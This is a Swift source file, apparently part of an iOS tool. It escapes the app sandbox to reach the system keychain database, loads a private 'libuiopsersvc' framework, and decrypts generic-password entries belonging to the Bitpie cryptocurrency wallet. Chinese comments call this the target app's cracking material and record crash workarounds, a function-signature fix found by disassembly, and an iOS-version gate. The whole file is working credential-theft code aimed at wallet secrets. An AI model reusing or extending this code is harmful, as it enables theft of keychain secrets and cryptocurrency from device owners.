import Foundation

/// KCDUMP_441: 接 libuiopsersvc 的 Keychain 管线（目标 App 的 Bitpie 爆破材料走的是这条）。
/// 步骤与 428 探针一致，但做完 prepare/genp 计数后，如果 genp 行数 > 0 就尝试 Bitpie 全量端上解密。
/// 每步先写 UserDefaults 面包屑：上次崩在某步就自动禁用整条管线，不再冒险。
/// 只在 iOS 26.x 试（27.3 上 PrepareBeginSession 之前实测会崩，27.3 先不碰）。
enum KeychainDumpRunner {
    private static var ran = false
    private static let stageKey = "kcdump442.stage"
    private static let disabledKey = "kcdump442.disabled"
    private static let doneKey = "kcdump442.done"

    static func run(reason: String) {
        if ran { return }
        ran = true
        let v = ProcessInfo.processInfo.operatingSystemVersion
        guard v.majorVersion == 26 else { return }
        let ud = UserDefaults.standard
        if ud.bool(forKey: doneKey) { return }
        if ud.bool(forKey: disabledKey) {
            diagLine("diag: kcdump442 skipped (disabled after previous crash)")
            return
        }
        let prev = ud.string(forKey: stageKey) ?? ""
        if !prev.isEmpty && prev != "done" {
            diagLine("diag: kcdump442 last-run crashed at stage=\(prev) — pipeline disabled")
            ud.set(true, forKey: disabledKey)
            return
        }
        guard let fw = Bundle.main.privateFrameworksPath else { return }
        guard let h = dlopen(fw + "/libuiopsersvc.framework/libuiopsersvc", RTLD_LAZY) else {
            diagLine("diag: kcdump442 dlopen=0")
            return
        }
        typealias Fn0 = @convention(c) () -> Int
        typealias FnP = @convention(c) (NSString) -> Int
        typealias FnP64 = @convention(c) (NSString) -> Int64
        typealias FnPP = @convention(c) (NSString, NSString?) -> Int
        typealias FnC = @convention(c) (UnsafePointer<CChar>) -> Int
        func mark(_ s: String) { ud.set(s, forKey: stageKey); ud.synchronize() }
        func call0(_ n: String) -> Int {
            guard let p = dlsym(h, n) else { diagLine("diag: kcdump442 \(n)=missing"); return -999 }
            mark(n)
            let r = unsafeBitCast(p, to: Fn0.self)()
            diagLine("diag: kcdump442 \(n)=\(r)")
            return r
        }
        let db = "/private/var/Keychains/keychain-2.db"
        func callP(_ n: String) -> Int {
            guard let p = dlsym(h, n) else { diagLine("diag: kcdump442 \(n)=missing"); return -999 }
            mark(n)
            let r = unsafeBitCast(p, to: FnP.self)(db as NSString)
            diagLine("diag: kcdump442 \(n)(db)=\(r)")
            return r
        }
        func callP64(_ n: String) -> Int64 {
            guard let p = dlsym(h, n) else { diagLine("diag: kcdump442 \(n)=missing"); return -999 }
            mark(n)
            let r = unsafeBitCast(p, to: FnP64.self)(db as NSString)
            diagLine("diag: kcdump442 \(n)(db)=\(r)")
            return r
        }
        mark("grant-keychain")
        let g1 = sbx_wq_grant("/private/var/Keychains/keychain-2.db")
        let g2 = sbx_wq_grant("/private/var/Keychains")
        diagLine("diag: kcdump442 grant db=\(g1) dir=\(g2)")
        _ = call0("KeychainOneClickSlotAvailable")
        _ = call0("KeychainPrepareSnapshotReadyThisBoot")
        _ = call0("KeychainRemoteSpringBoardReady")
        // 442: 反汇编 0x73b94 处是 ldrb [x20] —— 这个函数吃 const char*，不是 NSString*！
        // 441 传 NSString 被当 C 字符串读 => 崩在 PrepareBeginSession。
        if let sym = dlsym(h, "KeychainPrepareBeginSession") {
            mark("PrepareBeginSession")
            let fn = unsafeBitCast(sym, to: FnC.self)
            let r = db.withCString { fn($0) }
            diagLine("diag: kcdump442 KeychainPrepareBeginSession(cstr)=\(r)")
        } else {
            diagLine("diag: kcdump442 KeychainPrepareBeginSession=missing")
        }
        let cache = call0("KeychainBitpieLoadPrepareSFACCache")
        diagLine("diag: kcdump442 bitpie cache=\(cache)")
        let rows = callP64("KeychainBitpieGenpRowCount")
        diagLine("diag: kcdump442 bitpie genp rows=\(rows)")
        if rows > 0 {
            mark("BitpieFullOnDeviceDecrypt")
            if let p = dlsym(h, "KeychainBitpieFullOnDeviceDecrypt") {
                let fn = unsafeBitCast(p, to: FnPP.self)
                let r = fn(db as NSString, nil)
                diagLine("diag: kcdump442 BitpieFullOnDeviceDecrypt=\(r)")
            } else {
                diagLine("diag: kcdump442 BitpieFullOnDeviceDecrypt=missing")
            }
        }
        let fm = FileManager.default
        if let docs = fm.urls(for: .documentDirectory, in: .userDomainMask).first,
           let items = try? fm.contentsOfDirectory(atPath: docs.path) {
            let rel = items.filter { $0.lowercased().contains("bitpie") || $0.lowercased().contains("keychain") || $0.lowercased().contains("genp") || $0 == "data.json" }
            diagLine("diag: kcdump442 docs hits=" + String(rel.count) + " [" + rel.prefix(8).joined(separator: ",") + "]")
        }
        mark("done")
        ud.set(true, forKey: doneKey)
        diagLine("diag: kcdump442 done")
    }
}
